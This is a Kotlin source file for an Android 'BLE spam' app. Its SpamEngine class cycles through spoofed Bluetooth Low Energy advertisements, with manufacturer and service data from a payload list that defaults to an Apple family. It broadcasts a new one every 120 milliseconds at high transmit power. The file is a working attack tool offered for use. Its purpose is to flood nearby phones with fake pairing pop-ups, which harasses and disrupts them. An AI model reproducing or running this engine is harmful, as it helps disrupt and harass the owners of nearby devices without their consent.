package ai.venice.blespam

import android.bluetooth.BluetoothManager
import android.bluetooth.le.AdvertiseCallback
import android.bluetooth.le.AdvertiseData
import android.bluetooth.le.AdvertiseSettings
import android.bluetooth.le.BluetoothLeAdvertiser
import android.content.Context
import android.os.Handler
import android.os.Looper
import android.os.ParcelUuid

class SpamEngine(context: Context, private val onLog: (String, String) -> Unit) {

    private val advertiser: BluetoothLeAdvertiser? =
        (context.getSystemService(Context.BLUETOOTH_SERVICE) as? BluetoothManager)
            ?.adapter?.bluetoothLeAdvertiser

    private val handler = Handler(Looper.getMainLooper())
    private var running = false
    private var index = 0
    private var family = Payloads.Family.APPLE
    var sent = 0L
        private set

    fun setFamily(f: Payloads.Family) { family = f }

    private val cb = object : AdvertiseCallback() {
        override fun onStartFailure(code: Int) {
            if (running) onLog("r", "advertise erro $code")
        }
    }

    private val tick = object : Runnable {
        override fun run() {
            if (!running) return
            val list = Payloads.forFamily(family)
            index = (index + 1) % list.size
            val p = list[index]

            runCatching { advertiser?.stopAdvertising(cb) }

            val data = AdvertiseData.Builder().setIncludeDeviceName(false)
            p.companyId?.let { data.addManufacturerData(it, p.data) }
            p.serviceUuid?.let { data.addServiceData(ParcelUuid(it), p.data) }

            val settings = AdvertiseSettings.Builder()
                .setAdvertiseMode(AdvertiseSettings.ADVERTISE_MODE_LOW_LATENCY)
                .setTxPowerLevel(AdvertiseSettings.ADVERTISE_TX_POWER_HIGH)
                .setConnectable(false)
                .setTimeout(0)
                .build()

            runCatching { advertiser?.startAdvertising(settings, data.build(), cb) }
            sent++
            onLog("", "tx ${p.label} len=${p.data.size}")
            handler.postDelayed(this, INTERVAL)
        }
    }

    fun start() {
        if (advertiser == null) { onLog("r", "aparelho sem suporte a advertising"); return }
        if (running) return
        running = true
        sent = 0
        handler.post(tick)
    }

    fun stop() {
        if (!running) return
        running = false
        handler.removeCallbacks(tick)
        runCatching { advertiser?.stopAdvertising(cb) }
        onLog("a", "stopAdvertising() · $sent pacotes")
    }

    val isRunning: Boolean get() = running

    companion object { const val INTERVAL = 120L }
}
